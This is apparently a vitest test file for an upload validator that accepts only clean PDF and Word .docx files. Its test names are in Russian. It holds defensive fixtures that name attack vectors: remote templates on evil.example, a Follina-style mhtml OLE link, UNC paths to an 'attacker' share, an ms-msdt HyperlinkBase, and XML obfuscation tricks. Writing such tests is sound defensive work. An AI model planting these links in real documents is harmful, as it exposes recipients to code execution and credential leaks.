import { describe, expect, it } from 'vitest';
import { CONTENT_TYPES, concat, extraField, zip, type ZipEntry as ZipItem } from '../test/zip';
import { checkDocument, readLimited, readZipDirectory } from './documents';

const enc = new TextEncoder();

const DOCX = ['[Content_Types].xml', '_rels/.rels', 'word/document.xml', 'word/styles.xml'];

/** Как чтение из хранилища: байты с start по end включительно; считает обращения. */
function reader(data: Uint8Array) {
  const calls: Array<[number, number]> = [];
  return {
    calls,
    read: async (start: number, end: number) => {
      calls.push([start, end]);
      return data.slice(start, end + 1);
    },
  };
}

const check = (data: Uint8Array) => checkDocument(data.byteLength, reader(data).read);

describe('проверка PDF и Word по содержимому', () => {
  it('PDF — только файл, который начинается с «%PDF-»', async () => {
    expect(await check(enc.encode('%PDF-1.7\n1 0 obj\n<<>>\nendobj\n%%EOF'))).toEqual({
      ok: true,
      kind: 'pdf',
    });
    // маркер не в начале — не PDF: так прячут программу или страницу под видом PDF
    expect(await check(concat(new Uint8Array(500).fill(32), enc.encode('%PDF-1.4\n')))).toEqual({
      ok: false,
      error: 'not_document',
    });
  });

  it.each([
    [
      'программа Windows с маркером PDF внутри',
      concat(enc.encode('MZ'), new Uint8Array(62), enc.encode('%PDF-1.7\n')),
    ],
    ['скрипт с маркером PDF в комментарии', enc.encode('//%PDF-1.7\nWScript.Echo(1)')],
    [
      'страница с маркером PDF в комментарии',
      enc.encode('<!--%PDF-1.7--><html><script>1</script>'),
    ],
  ])('%s — не PDF', async (_what, data) => {
    expect(await check(data)).toEqual({ ok: false, error: 'not_document' });
  });

  it('PDF, который одновременно ZIP (полиглот), не принимается', async () => {
    const polyglot = zip([...DOCX, 'word/vbaProject.bin'], { prefix: enc.encode('%PDF-1.7\n') });
    expect(await check(polyglot)).toEqual({ ok: false, error: 'not_document' });
  });

  it('Word (.docx) — ZIP с [Content_Types].xml и word/document.xml', async () => {
    expect(await check(zip(DOCX))).toEqual({ ok: true, kind: 'document' });
    // имена в оглавлении без учёта регистра, как их читает Word
    expect(await check(zip(['[content_types].xml', 'Word/Document.xml']))).toEqual({
      ok: true,
      kind: 'document',
    });
  });

  it.each([
    ['макросы', [...DOCX, 'word/vbaProject.bin']],
    ['макросы, путь через обратную косую черту', [...DOCX, 'word\\vbaProject.bin']],
    ['элементы ActiveX', [...DOCX, 'word/activeX/activeX1.xml']],
    [
      'вложенная таблица с макросами',
      [...DOCX, 'word/embeddings/Microsoft_Excel_Macro-Enabled_Worksheet.xlsm'],
    ],
  ])('Word с %s не принимается', async (_what, names) => {
    expect(await check(zip(names))).toEqual({ ok: false, error: 'word_macros' });
  });

  it('встроенные объекты OLE (в них бывают программы и макросы) не принимаются', async () => {
    expect(await check(zip([...DOCX, 'word/embeddings/oleObject1.bin']))).toEqual({
      ok: false,
      error: 'word_objects',
    });
    // обычная вложенная таблица и настройки печати — можно
    expect(
      await check(
        zip([
          ...DOCX,
          'word/embeddings/Microsoft_Excel_Worksheet.xlsx',
          'word/printerSettings/printerSettings1.bin',
        ]),
      ),
    ).toEqual({ ok: true, kind: 'document' });
  });

  it('другой ZIP (таблица Excel, архив) — не документ', async () => {
    expect(await check(zip(['[Content_Types].xml', 'xl/workbook.xml']))).toEqual({
      ok: false,
      error: 'not_document',
    });
    expect(await check(zip(['photo.jpg', 'word/document.xml']))).toEqual({
      ok: false,
      error: 'not_document',
    });
  });

  it('старый Word (.doc) и Word с паролем — просим сохранить как .docx или PDF', async () => {
    const ole = new Uint8Array([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1, 0, 0, 0]);
    expect(await check(ole)).toEqual({ ok: false, error: 'old_word' });
  });

  it.each([
    ['программа', concat(enc.encode('MZ'), new Uint8Array(100))],
    ['страница', enc.encode('<!doctype html><script>alert(1)</script>')],
    ['картинка', new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a])],
  ])('%s под видом документа не принимается', async (_what, data) => {
    expect(await check(data)).toEqual({ ok: false, error: 'not_document' });
  });

  describe('[Content_Types].xml: что Word на самом деле загрузит', () => {
    const types = (extra: string) => CONTENT_TYPES.replace('</Types>', `${extra}</Types>`);
    const withTypes = (xml: string | Uint8Array, more: string[] = []) =>
      zip([{ name: '[Content_Types].xml', data: xml }, ...DOCX.slice(1), ...more]);

    it('обычный документ, в том числе сжатый, как у Word', async () => {
      expect(await check(withTypes(CONTENT_TYPES))).toEqual({ ok: true, kind: 'document' });
      expect(await check(zip(DOCX.map((name) => ({ name, deflate: true }))))).toEqual({
        ok: true,
        kind: 'document',
      });
    });

    it.each([
      [
        'переименованный проект VBA',
        types(
          '<Override PartName="/word/macros.dat" ContentType="application/vnd.ms-office.vbaProject"/>',
        ),
        ['word/macros.dat'],
      ],
      [
        'документ с макросами (macroEnabled)',
        CONTENT_TYPES.replace('document.main+xml', 'document.macroEnabled.main+xml').replace(
          'openxmlformats-officedocument.wordprocessingml',
          'ms-word',
        ),
        [],
      ],
      [
        'макросы, спрятанные ссылкой на символ',
        types(
          '<Override PartName="/word/m.dat" ContentType="application/vnd.ms-office.vba&#80;roject"/>',
        ),
        ['word/m.dat'],
      ],
      [
        'макросы, спрятанные шестнадцатеричной ссылкой',
        types(
          '<Override PartName="/word/m.dat" ContentType="application/vnd.ms-office.vb&#x61;Project"/>',
        ),
        ['word/m.dat'],
      ],
      [
        'элемент ActiveX',
        types(
          '<Override PartName="/word/x.xml" ContentType="application/vnd.ms-office.activeX+xml"/>',
        ),
        ['word/x.xml'],
      ],
    ])('%s — макросы', async (_what, xml, more) => {
      expect(await check(withTypes(xml, more))).toEqual({ ok: false, error: 'word_macros' });
    });

    it('объект OLE под другим именем или по расширению — встроенный объект', async () => {
      const ole = 'application/vnd.openxmlformats-officedocument.oleObject';
      expect(
        await check(
          withTypes(types(`<Override PartName="/word/media/x.dat" ContentType="${ole}"/>`), [
            'word/media/x.dat',
          ]),
        ),
      ).toEqual({ ok: false, error: 'word_objects' });
      expect(
        await check(
          withTypes(types(`<Default Extension="bin" ContentType="${ole}"/>`), ['word/media/x.bin']),
        ),
      ).toEqual({ ok: false, error: 'word_objects' });
      // объявление без такого файла ничего не значит
      expect(
        await check(withTypes(types(`<Default Extension="bin" ContentType="${ole}"/>`))),
      ).toEqual({
        ok: true,
        kind: 'document',
      });
    });

    it('тысячи объявлений и записей не подвешивают проверку', async () => {
      const ole = 'application/vnd.openxmlformats-officedocument.oleObject';
      const names = Array.from({ length: 15_000 }, (_, i) => `x/${i}`);
      const many = (n: number) =>
        types(
          Array.from(
            { length: n },
            (_, i) => `<Default Extension="q${i}" ContentType="${ole}"/>`,
          ).join(''),
        );
      const started = performance.now();
      expect(await check(withTypes(many(9_000), names))).toMatchObject({ ok: true });
      expect(performance.now() - started).toBeLessThan(2_000); // перебором — секунды
    });

    it('UTF-16, как разрешает стандарт; DTD и неизвестное сжатие — не документ', async () => {
      const utf16 = (text: string) => {
        const out = new Uint8Array(2 + text.length * 2);
        out.set([0xff, 0xfe]);
        for (let i = 0; i < text.length; i++)
          new DataView(out.buffer).setUint16(2 + i * 2, text.charCodeAt(i), true);
        return out;
      };
      const types16 = CONTENT_TYPES.replace('encoding="UTF-8"', 'encoding="UTF-16"');
      expect(await check(withTypes(utf16(types16)))).toEqual({ ok: true, kind: 'document' });
      expect(
        await check(
          withTypes(utf16(types16.replace('document.main', 'document.macroEnabled.main'))),
        ),
      ).toEqual({ ok: false, error: 'word_macros' });
      // файл в UTF-16, а в объявлении UTF-8: разные программы прочтут его по-разному
      expect(await check(withTypes(utf16(CONTENT_TYPES)))).toEqual({
        ok: false,
        error: 'not_document',
      });
      expect(
        await check(
          withTypes(
            CONTENT_TYPES.replace('<Types', '<!DOCTYPE t [<!ENTITY m "vbaProject">]><Types'),
          ),
        ),
      ).toEqual({ ok: false, error: 'not_document' });
      expect(
        await check(zip([{ name: '[Content_Types].xml', method: 12 }, ...DOCX.slice(1)])),
      ).toEqual({ ok: false, error: 'not_document' });
    });

    it('слишком большой или зашифрованный [Content_Types].xml — не документ', async () => {
      const huge = {
        name: '[Content_Types].xml',
        data: ' '.repeat(5 * 1024 * 1024),
        deflate: true,
      };
      expect(await check(zip([huge, ...DOCX.slice(1)]))).toEqual({
        ok: false,
        error: 'not_document',
      });
      expect(
        await check(zip([{ name: '[Content_Types].xml', flags: 1 }, ...DOCX.slice(1)])),
      ).toEqual({ ok: false, error: 'not_document' });
    });
  });

  describe('связи с внешними файлами: что Word загрузит при открытии', () => {
    const NS = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships';
    const PKG = 'http://schemas.openxmlformats.org/package/2006/relationships';
    const EVIL = 'https://evil.example/t.dotm';
    const rels = (...items: string[]) =>
      '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>' +
      '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
      items.join('') +
      '</Relationships>';
    const rel = (type: string, target: string, external = true) =>
      `<Relationship Id="r${type.length}" Type="${NS}/${type}" Target="${target}"${external ? ' TargetMode="External"' : ''}/>`;
    const withRels = (name: string, xml: string) =>
      zip([...DOCX, { name, data: xml, deflate: true }]);

    it.each([
      [
        'гиперссылка на сайт',
        'word/_rels/document.xml.rels',
        rel('hyperlink', 'https://example.ru/книга'),
      ],
      [
        'картинка внутри документа',
        'word/_rels/document.xml.rels',
        rel('image', 'media/image1.png', false),
      ],
      [
        'шаблон с диска автора',
        'word/_rels/settings.xml.rels',
        rel('attachedTemplate', 'file:///C:\\Users\\Автор\\Templates\\Конспект.dotx'),
      ],
      [
        'шаблон с диска автора без file:',
        'word/_rels/settings.xml.rels',
        rel('attachedTemplate', 'D:\\Шаблоны\\Урок.dotx'),
      ],
      [
        'шаблон с диска автора на Mac',
        'word/_rels/settings.xml.rels',
        rel('attachedTemplate', 'file:///Users/avtor/Library/Templates/Normal.dotm'),
      ],
      [
        'шаблон рядом с документом (так пишут старые версии Word)',
        'word/_rels/settings.xml.rels',
        rel('attachedTemplate', 'Normal.dotm'),
      ],
      [
        'источник рассылки с диска автора',
        'word/_rels/settings.xml.rels',
        rel('mailMergeSource', 'file:///C:\\Documents%20and%20Settings\\Список.docx'),
      ],
      [
        'связанная картинка с диска автора',
        'word/_rels/document.xml.rels',
        rel('image', 'C:\\Users\\Автор\\a.png'),
      ],
    ])('%s — можно', async (_what, name, item) => {
      expect(await check(withRels(name, rels(item)))).toEqual({ ok: true, kind: 'document' });
    });

    it.each([
      [
        'шаблон из интернета',
        'word/_rels/settings.xml.rels',
        rel('attachedTemplate', 'https://evil.example/t.dotm'),
      ],
      [
        'картинка из сетевой папки',
        'word/_rels/header1.xml.rels',
        rel('image', '\\\\server\\share\\a.png'),
      ],
      [
        'сетевая папка через file:',
        'word/_rels/settings.xml.rels',
        rel('attachedTemplate', 'file://server/share/t.dotm'),
      ],
      [
        'сетевая папка путём Windows NT',
        'word/_rels/settings.xml.rels',
        rel('attachedTemplate', '\\??\\UNC\\server\\share\\t.dotm'),
      ],
      [
        'сетевая папка через file: с кодом «\\»',
        'word/_rels/settings.xml.rels',
        rel('attachedTemplate', 'file:///%5c%5cserver/share/t.dotm'),
      ],
      [
        'адрес, спрятанный ссылкой на символ',
        'word/_rels/settings.xml.rels',
        rel('attachedTemplate', 'https&#58;//evil.example/t.dotm'),
      ],
      [
        'рамка со страницей',
        'word/_rels/webSettings.xml.rels',
        rel('frame', 'http://evil.example/'),
      ],
      [
        'адрес во «внутренней» связи',
        'word/_rels/document.xml.rels',
        rel('image', 'https://evil.example/a.png', false),
      ],
      [
        'адрес в связях самого пакета',
        '_rels/.rels',
        rel('officeDocument', '//evil.example/doc.xml', false),
      ],
    ])('%s — нельзя', async (_what, name, item) => {
      const docx =
        name === '_rels/.rels'
          ? zip([DOCX[0]!, { name, data: rels(item) }, ...DOCX.slice(2)])
          : withRels(name, rels(item));
      expect(await check(docx)).toEqual({ ok: false, error: 'word_external' });
    });

    it('объект по адресу (как в уязвимости Follina) — объект другой программы', async () => {
      const follina = rel(
        'oleObject',
        'mhtml:https://evil.example/x.html!x-usc:https://evil.example/x.html',
      );
      expect(await check(withRels('word/_rels/document.xml.rels', rels(follina)))).toEqual({
        ok: false,
        error: 'word_objects',
      });
    });

    it('тег не спрятать: «>» в значении, ссылка на символ, префикс пространства имён', async () => {
      const template = 'https://evil.example/t.dotm';
      const NSR = `${NS}/attachedTemplate`;
      for (const item of [
        `<Relationship Id="&#62;" Type="${NSR}" Target="${template}" TargetMode="External"/>`,
        `<Relationship Id="a>b" Type="${NSR}" Target="${template}" TargetMode="External"/>`,
        `<r:Relationship xmlns:r="x" Id="r1" Type="${NSR}" Target="${template}" TargetMode="External"/>`,
        // префикс не латиницей: для Word это тот же элемент
        `<я:Relationship xmlns:я="${PKG}" Id="r1" Type="${NSR}" Target="${template}" TargetMode="External"/>`,
        `<Relationship Id='r1' Type='${NSR}' Target='${template}' TargetMode='External'/>`,
        `<Relationship${' '.repeat(5000)}Id="r1" Type="${NSR}" Target="${template}" TargetMode="External"/>`,
        // перевод строки и табуляция внутри значения, пробелы и регистр
        `<Relationship Id="r1" Type="${NSR}" Target=" HTTPS://evil.example/t.dotm" TargetMode="&#9;External\n"/>`,
        `<Relationship Id="r1" Type="${NSR}" Target="${template}" TargetMode="External"></Relationship>`,
      ]) {
        expect(await check(withRels('word/_rels/settings.xml.rels', rels(item)))).toEqual({
          ok: false,
          error: 'word_external',
        });
      }
      // то же в [Content_Types].xml: объект OLE за «&#62;» и за префиксом не латиницей
      const ole = 'application/vnd.openxmlformats-officedocument.oleObject';
      expect(
        await check(
          zip([
            {
              name: '[Content_Types].xml',
              data: CONTENT_TYPES.replace(
                '</Types>',
                `<ü:Override xmlns:ü="x" PartName="/word/embeddings/x.dat" ContentType="${ole}"/></Types>`,
              ),
            },
            ...DOCX.slice(1),
            'word/embeddings/x.dat',
          ]),
        ),
      ).toEqual({ ok: false, error: 'word_objects' });
      expect(
        await check(
          zip([
            {
              name: '[Content_Types].xml',
              data: CONTENT_TYPES.replace(
                '</Types>',
                `<Override PartName="/word/x&#62;" ContentType="${ole}"/></Types>`,
              ),
            },
            ...DOCX.slice(1),
          ]),
        ),
      ).toEqual({ ok: false, error: 'word_objects' });
    });

    it.each([
      ['незакрытый тег', rels() + `<Relationship Id="r1" Target="${EVIL}" TargetMode="External"`],
      [
        'текст внутри связи',
        rels(`<Relationship Id="r1" Type="${NS}/image" Target="a.png">x</Relationship>`),
      ],
      ['текст между связями', rels('x')],
      ['CDATA', rels('<![CDATA[x]]>')],
      [
        'вложенный элемент',
        rels(`<Relationship Id="r1" Type="${NS}/image" Target="a.png"><x/></Relationship>`),
      ],
      [
        'неизвестная сущность',
        rels(`<Relationship Id="&foo;" Type="${NS}/image" Target="a.png"/>`),
      ],
      ['«&» без ссылки', rels(`<Relationship Id="a&b" Type="${NS}/image" Target="a.png"/>`)],
      [
        'ссылка на символ, которого нет в XML',
        rels(`<Relationship Id="&#0;" Type="${NS}/image" Target="a.png"/>`),
      ],
      [
        'ссылка «&#X» с заглавной',
        rels(`<Relationship Id="&#X41;" Type="${NS}/image" Target="a.png"/>`),
      ],
      [
        'повтор атрибута',
        rels(`<Relationship Id="r1" Id="r2" Type="${NS}/image" Target="a.png"/>`),
      ],
      [
        'тот же атрибут с другим префиксом',
        rels(
          `<Relationship xmlns:x="${PKG}" Id="r1" Type="${NS}/attachedTemplate" Target="${EVIL}" TargetMode="Internal" x:TargetMode="External"/>`,
        ),
      ],
      ['атрибут без кавычек', rels(`<Relationship Id=r1 Type="${NS}/image" Target="a.png"/>`)],
      ['чужой элемент', rels('<Override PartName="/x" ContentType="x"/>')],
      ['чужой корень', CONTENT_TYPES],
      ['второй корень', rels() + '<Relationships/>'],
      ['закрывающий тег не того элемента', rels().replace('</Relationships>', '</Relationship>')],
      ['объявление XML не в начале', ` ${rels()}`],
      ['пустой файл', ''],
    ])('%s — не документ, а не пропуск', async (_what, xml) => {
      expect(await check(withRels('word/_rels/settings.xml.rels', xml))).toEqual({
        ok: false,
        error: 'not_document',
      });
    });

    it('испорченный длинный файл связей разбирается быстро', async () => {
      const junk = '<Relationship '.repeat(150_000); // 2 МБ незакрытых тегов
      const at = performance.now();
      expect(await check(withRels('word/_rels/document.xml.rels', junk))).toEqual({
        ok: false,
        error: 'not_document',
      });
      expect(performance.now() - at).toBeLessThan(3000);
    }, 20_000);

    it('размер в оглавлении меньше настоящего — не документ', async () => {
      const xml = rels(rel('hyperlink', 'https://example.ru/'));
      expect(
        await check(
          zip([
            ...DOCX,
            { name: 'word/_rels/document.xml.rels', data: xml, deflate: true, size: 10 },
          ]),
        ),
      ).toEqual({ ok: false, error: 'not_document' });
    });

    it('DTD в связях и слишком много файлов связей — не документ', async () => {
      expect(
        await check(
          withRels(
            'word/_rels/document.xml.rels',
            rels().replace('<Relationships', '<!DOCTYPE r><Relationships'),
          ),
        ),
      ).toEqual({ ok: false, error: 'not_document' });
      const many = Array.from({ length: 201 }, (_, i) => `word/_rels/part${i}.xml.rels`);
      expect(await check(zip([...DOCX, ...many]))).toEqual({ ok: false, error: 'not_document' });
    });

    it.each([
      ['внутри документа', rel('aFChunk', 'afchunk1.mht', false)],
      ['по адресу', rel('aFChunk', 'https://evil.example/a.html')],
    ])('вставка из другого файла (altChunk) %s — просим пересохранить в Word', async (_w, item) => {
      expect(await check(withRels('word/_rels/document.xml.rels', rels(item)))).toEqual({
        ok: false,
        error: 'word_chunk',
      });
    });

    describe('вставка altChunk по элементу в тексте, через связь любого типа', () => {
      const W = 'http://schemas.openxmlformats.org/wordprocessingml/2006/main';
      const story = (inner: string) =>
        `<?xml version="1.0" encoding="UTF-8" standalone="yes"?><w:document xmlns:w="${W}"><w:body>${inner}</w:body></w:document>`;
      const chunk = '<w:altChunk r:id="rId7"/>';
      const withStory = (name: string, xml: string | Uint8Array, more: ZipItem[] = []) =>
        zip([
          ...DOCX.filter((n) => n !== name),
          { name, data: xml, deflate: true },
          {
            name: 'word/_rels/document.xml.rels',
            data: rels(rel('image', 'media/image1.png', false).replace(/Id="[^"]+"/, 'Id="rId7"')),
          },
          ...more,
        ]);

      it.each([
        ['в тексте документа, связь — картинка', 'word/document.xml', chunk],
        ['с другим префиксом', 'word/document.xml', '<x:altChunk xmlns:x="urn:w" r:id="rId7"/>'],
        ['в колонтитуле', 'word/header1.xml', `<w:p/>${chunk}`],
        ['очень длинный префикс', 'word/document.xml', `<${'p'.repeat(70_000)}:altChunk/>`],
      ])('%s — просим пересохранить', async (_what, name, inner) => {
        expect(await check(withStory(name, story(inner)))).toEqual({
          ok: false,
          error: 'word_chunk',
        });
      });

      it('в тексте документа в UTF-16 — тоже', async () => {
        const xml = story(chunk).replace('UTF-8', 'UTF-16');
        const out = new Uint8Array(2 + xml.length * 2);
        out.set([0xff, 0xfe]);
        for (let i = 0; i < xml.length; i++)
          new DataView(out.buffer).setUint16(2 + i * 2, xml.charCodeAt(i), true);
        expect(await check(withStory('word/document.xml', out))).toEqual({
          ok: false,
          error: 'word_chunk',
        });
      });

      it('в части под именем картинки, на которую ведёт связь текста документа, — тоже', async () => {
        const packageRels = rels(
          `<Relationship Id="rId1" Type="${NS}/officeDocument" Target="word/media/text.png"/>`,
        );
        const data = zip([
          DOCX[0]!,
          { name: '_rels/.rels', data: packageRels },
          ...DOCX.slice(2),
          { name: 'word/media/text.png', data: story(chunk), deflate: true },
        ]);
        expect(await check(data)).toEqual({ ok: false, error: 'word_chunk' });
      });

      it('слово altChunk в тексте или в имени другого элемента — можно', async () => {
        const inner =
          '<w:p><w:r><w:t>Пример: &lt;w:altChunk r:id="x"/&gt; и w:altChunk </w:t></w:r></w:p><w:altChunkPr/>';
        expect(await check(withStory('word/document.xml', story(inner)))).toEqual({
          ok: true,
          kind: 'document',
        });
      });

      it('слишком много частей разметки — не документ, без сотен чтений', async () => {
        const many = Array.from({ length: 1001 }, (_, i) => `word/diagrams/d${i}.xml`);
        const data = zip([...DOCX, ...many]);
        const r = reader(data);
        expect(await checkDocument(data.byteLength, r.read)).toEqual({
          ok: false,
          error: 'not_document',
        });
        expect(r.calls.length).toBeLessThan(10);
      });
    });

    describe('данные диаграммы из книги Excel', () => {
      const CHART = 'application/vnd.openxmlformats-officedocument.drawingml.chart+xml';
      /**
       * Документ с диаграммой: связь «chart» из текста, часть диаграммы с её типом и
       * связи диаграммы. part — где лежит часть, kind — тип связи на неё.
       */
      const withChart = (
        chartRels: string,
        { part = 'word/charts/chart1.xml', kind = 'chart', typed = true } = {},
      ) =>
        zip([
          {
            name: '[Content_Types].xml',
            data: typed
              ? CONTENT_TYPES.replace(
                  '</Types>',
                  `<Override PartName="/${part}" ContentType="${CHART}"/></Types>`,
                )
              : CONTENT_TYPES,
          },
          ...DOCX.slice(1),
          {
            name: 'word/_rels/document.xml.rels',
            data: rels(`<Relationship Id="rId9" Type="${NS}/${kind}" Target="/${part}"/>`),
          },
          { name: part, data: '<c:chartSpace xmlns:c="urn:c"/>' },
          { name: part.replace(/([^/]+)$/, '_rels/$1.rels'), data: chartRels },
        ]);

      it.each([
        ['с диска автора', 'file:///C:\\Users\\Автор\\Документы\\Данные.xlsx'],
        ['с диска автора на Mac', 'file:///Users/avtor/Documents/Данные.xlsx'],
        ['рядом с документом', 'Данные.xlsx'],
      ])('%s — можно: Word их только читает, и то по кнопке', async (_what, target) => {
        expect(await check(withChart(rels(rel('oleObject', target))))).toEqual({
          ok: true,
          kind: 'document',
        });
      });

      it.each([
        ['из интернета', 'https://evil.example/d.xlsx'],
        ['из сетевой папки', '\\\\attacker\\share\\d.xlsx'],
        ['из сетевой папки путём Windows NT', '\\??\\UNC\\attacker\\share\\d.xlsx'],
        ['из сетевой папки через file: с четырьмя «/»', 'file:////attacker/share/d.xlsx'],
      ])('%s — нельзя', async (_what, target) => {
        expect(await check(withChart(rels(rel('oleObject', target))))).toEqual({
          ok: false,
          error: 'word_external',
        });
      });

      it('объект OLE внутри диаграммы — объект другой программы', async () => {
        const item = rel('oleObject', '../embeddings/oleObject1.bin', false);
        expect(await check(withChart(rels(item)))).toEqual({ ok: false, error: 'word_objects' });
      });

      it.each([
        ['колонтитул в папке диаграмм', { part: 'word/charts/header1.xml', kind: 'header' }],
        [
          'сам текст документа в папке диаграмм',
          { part: 'word/charts/main.xml', kind: 'officeDocument' },
        ],
        ['часть без типа диаграммы', { typed: false }],
        ['папка charts не в word/', { part: 'customXml/charts/item1.xml', kind: 'customXml' }],
      ])('связанный объект: %s — не диаграмма, объект другой программы', async (_what, opts) => {
        const item = rel('oleObject', 'C:\\Users\\Public\\x.xlsx');
        expect(await check(withChart(rels(item), opts))).toEqual({
          ok: false,
          error: 'word_objects',
        });
      });
    });

    describe('база гиперссылок в свойствах документа (docProps/app.xml)', () => {
      const PROPS = `${NS}/extended-properties`;
      const rootRels = (type = PROPS, target = 'docProps/app.xml') =>
        rels(
          `<Relationship Id="rId1" Type="${NS}/officeDocument" Target="word/document.xml"/>`,
          `<Relationship Id="rId2" Type="${type}" Target="${target}"/>`,
        );
      const app = (base: string) =>
        '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>' +
        '<Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/extended-properties">' +
        `<Template>Normal.dotm</Template>${base}<Pages>1</Pages></Properties>`;
      const withBase = (base: string, packageRels = rootRels()) =>
        zip([
          DOCX[0]!,
          { name: '_rels/.rels', data: packageRels },
          ...DOCX.slice(2),
          { name: 'docProps/app.xml', data: app(base), deflate: true },
        ]);

      it.each([
        ['сайт', '<HyperlinkBase>https://example.ru/</HyperlinkBase>'],
        ['папка рядом с документом', '<HyperlinkBase>Конспекты\\</HyperlinkBase>'],
        ['пустая', '<HyperlinkBase></HyperlinkBase>'],
        ['пустой элемент', '<HyperlinkBase/>'],
        ['не задана', ''],
      ])('%s — можно', async (_what, base) => {
        expect(await check(withBase(base))).toEqual({ ok: true, kind: 'document' });
      });

      it.each([
        ['сетевая папка', '<HyperlinkBase>\\\\attacker\\share\\</HyperlinkBase>'],
        ['сетевая папка через file:', '<HyperlinkBase>file://attacker/share/</HyperlinkBase>'],
        [
          'сетевая папка ссылками на символы',
          '<HyperlinkBase>&#92;&#92;attacker&#92;share&#92;</HyperlinkBase>',
        ],
        [
          'адрес, который запускает программу, с префиксом',
          '<ep:HyperlinkBase>ms-msdt:/id PCWDiagnostic</ep:HyperlinkBase>',
        ],
        [
          'сетевая папка путём Windows NT',
          '<HyperlinkBase>\\??\\UNC\\attacker\\share\\</HyperlinkBase>',
        ],
      ])('%s — нельзя', async (_what, base) => {
        expect(await check(withBase(base))).toEqual({ ok: false, error: 'word_link' });
      });

      it.each([
        [
          '«/>» в значении атрибута',
          '<HyperlinkBase xml:lang="/>">\\\\attacker\\share\\</HyperlinkBase>',
        ],
        [
          '«>» в значении атрибута',
          "<HyperlinkBase xmlns:z='>'>\\\\attacker\\share\\</HyperlinkBase>",
        ],
        [
          'любой атрибут',
          '<HyperlinkBase xml:space="preserve">https://example.ru/</HyperlinkBase>',
        ],
      ])('у элемента базы гиперссылки %s — не документ: Word их не пишет', async (_what, base) => {
        expect(await check(withBase(base))).toEqual({ ok: false, error: 'not_document' });
      });

      it('строгий вариант формата и путь с «/» в начале — проверяются так же', async () => {
        const strict = rootRels(
          'http://purl.oclc.org/ooxml/officeDocument/relationships/extendedProperties',
          '/docProps/app.xml',
        );
        const base = '<HyperlinkBase>\\\\attacker\\share\\</HyperlinkBase>';
        expect(await check(withBase(base, strict))).toEqual({ ok: false, error: 'word_link' });
      });

      it('свойства без связи: на обычном месте или объявленные в типах частей — тоже', async () => {
        const base = '<HyperlinkBase>\\\\attacker\\share\\</HyperlinkBase>';
        const unlinked = rels(
          `<Relationship Id="rId1" Type="${NS}/officeDocument" Target="word/document.xml"/>`,
        );
        expect(await check(withBase(base, unlinked))).toEqual({ ok: false, error: 'word_link' });
        const types = CONTENT_TYPES.replace(
          '</Types>',
          '<Override PartName="/docProps/props2.xml" ContentType="application/vnd.openxmlformats-officedocument.extended-properties+xml"/></Types>',
        );
        const declared = zip([
          { name: '[Content_Types].xml', data: types },
          { name: '_rels/.rels', data: unlinked },
          ...DOCX.slice(2),
          { name: 'docProps/props2.xml', data: app(base) },
        ]);
        expect(await check(declared)).toEqual({ ok: false, error: 'word_link' });
      });

      it('сотни частей свойств — не документ, без сотен чтений', async () => {
        const override = (i: number) =>
          `<Override PartName="/docProps/p${i}.xml" ContentType="application/vnd.openxmlformats-officedocument.extended-properties+xml"/>`;
        const types = CONTENT_TYPES.replace(
          '</Types>',
          `${Array.from({ length: 600 }, (_, i) => override(i)).join('')}</Types>`,
        );
        const data = zip([
          { name: '[Content_Types].xml', data: types },
          ...DOCX.slice(1),
          ...Array.from({ length: 600 }, (_, i) => ({ name: `docProps/p${i}.xml`, data: app('') })),
        ]);
        const r = reader(data);
        expect(await checkDocument(data.byteLength, r.read)).toEqual({
          ok: false,
          error: 'not_document',
        });
        expect(r.calls.length).toBeLessThan(10);
      });

      it('свойств нет в архиве или их не разобрать — не документ', async () => {
        expect(await check(withBase('', rootRels(PROPS, 'docProps/nope.xml')))).toEqual({
          ok: false,
          error: 'not_document',
        });
        const cdata = '<HyperlinkBase><![CDATA[\\\\attacker\\share]]></HyperlinkBase>';
        expect(await check(withBase(cdata))).toEqual({ ok: false, error: 'not_document' });
      });
    });
  });

  it.each([
    ['данные после конца архива', { trailing: new TextEncoder().encode('PK junk') }],
    ['промежуток между оглавлением и концом (ZIP64 или подделка)', { gap: 56 }],
    ['указатель ZIP64 перед записью конца', { zip64Locator: true }],
    ['многотомный архив', { disk: 1 }],
  ])('ZIP: %s — не документ', async (_what, options) => {
    expect(await check(zip(DOCX, options))).toEqual({ ok: false, error: 'not_document' });
  });

  it('перевод строки или нули после архива (так портят файл при пересылке) — не мешают', async () => {
    for (const trailing of [new Uint8Array([0x0a]), new Uint8Array(5)]) {
      expect(await check(zip(DOCX, { trailing }))).toEqual({ ok: true, kind: 'document' });
    }
  });

  it('повторяющиеся имена в оглавлении — не документ: программы берут разные копии', async () => {
    expect(await check(zip([...DOCX, 'word/document.xml']))).toEqual({
      ok: false,
      error: 'not_document',
    });
    expect(await check(zip([...DOCX, '[CONTENT_TYPES].XML']))).toEqual({
      ok: false,
      error: 'not_document',
    });
  });

  it('повреждённый ZIP: без оглавления, с оглавлением за концом файла, ZIP64', async () => {
    const good = zip(DOCX);
    expect(await check(good.slice(0, good.byteLength - 22))).toEqual({
      ok: false,
      error: 'not_document',
    });
    const broken = good.slice();
    new DataView(broken.buffer).setUint32(broken.byteLength - 22 + 16, 10_000_000, true);
    expect(await check(broken)).toEqual({ ok: false, error: 'not_document' });
    expect(await check(zip(DOCX, { zip64: true }))).toEqual({ ok: false, error: 'not_document' });
  });

  it('длинный комментарий в конце ZIP не мешает найти оглавление', async () => {
    expect(await check(zip(DOCX, { comment: 'к'.repeat(30_000) }))).toEqual({
      ok: true,
      kind: 'document',
    });
  });

  it('большое оглавление дочитывается отдельным запросом', async () => {
    const names = [
      ...DOCX,
      ...Array.from(
        { length: 1500 },
        (_, i) => `word/media/image-${String(i).padStart(5, '0')}.png`,
      ),
    ];
    const data = zip(names);
    const r = reader(data);
    expect(await checkDocument(data.byteLength, r.read)).toEqual({ ok: true, kind: 'document' });
    // начало, хвост, оглавление целиком, затем два служебных файла и две части
    // разметки — каждый одним запросом (заголовок записи вместе с содержимым):
    // [Content_Types].xml, _rels/.rels, word/document.xml и word/styles.xml. Картинки — нет.
    expect(r.calls.length).toBe(7);
    const listed = await readZipDirectory(
      data.byteLength,
      data.slice(data.byteLength - 1000),
      r.read,
    );
    expect(listed?.entries).toHaveLength(names.length);
